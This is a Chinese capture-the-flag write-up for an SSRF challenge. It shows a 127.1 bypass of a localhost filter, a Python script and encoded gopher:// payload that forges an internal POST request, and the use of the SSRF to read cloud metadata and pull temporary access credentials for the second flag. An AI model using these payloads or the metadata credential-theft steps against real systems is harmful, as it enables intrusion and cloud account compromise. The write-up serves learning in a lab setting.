出了一个SSRF，就是一个图片解析功能，可以访问内网，用gopher://协议发送POST请求拿到一段flag。在通过云对象存储拿到另一段flag。
因为localhost和127.0.0.1被禁止了，可以用127.1或者其他的一些进制绕过。
访问到一个页面
```php
<?php  
include('flag.php');  
  
$a = $_POST['cmd'];  
if ($a === 'bigx') {  
    echo $flag;  
}  
  
 
  
show_source(__FILE__);
```
所以可以通过gopher://协议发送POST请求
```python
import urllib.parse  
  
test = """POST /index.php HTTP/1.1  
Host: 127.0.0.1:80  
Content-Type: application/x-www-form-urlencoded  
Content-Length: 8  
  
cmd=bigx"""  
# 后面一定要有回车，回车表示http请求结束。  
tmp = urllib.parse.quote(test)  
new = tmp.replace("%0A", "%0D%0A")  
result = 'gopher://127.1:80/_' + urllib.parse.quote(new)  
print(result)
```
payload
```
/?url=gopher://127.1:80/_POST%2520/index.php%2520HTTP/1.1%250D%250AHost%253A%2520127.0.0.1%253A80%250D%250AContent-Type%253A%2520application/x-www-form-urlencoded%250D%250AContent-Length%253A%25208%250D%250A%250D%250Acmd%253Dbigx
```
拿到第一段flag。
接下来就是云元数据泄露，拿到临时凭证来拿flag。
```
http://metadata:1338/latest/meta-data/ram/security-credentials/
```
这样列出实例角色名，列出是oss-flag-role
```
http://metadata:1338/latest/meta-data/ram/security-credentials/oss-flag-role
```
这样访问拿到临时凭证
```
{"AccessKeyId":"LTAI5b702535c0c50d4e2451b141","AccessKeySecret":"bc7e9fc5dd6e0a224dbc390e39de9ad849a6cc1f72cc004c3f69c3bb6f5c5bcd","Code":"Success","Expiration":"2030-12-31T23:59:59Z","LastUpdated":"2024-01-01T00:00:00Z","SecurityToken":"59e9f03a7905707087c486a96ba3fb9dfcb418d1b173569c05960f6d673f72b0"}
```
再把凭证写到/exchange.php里就可以拿到第二段flag。

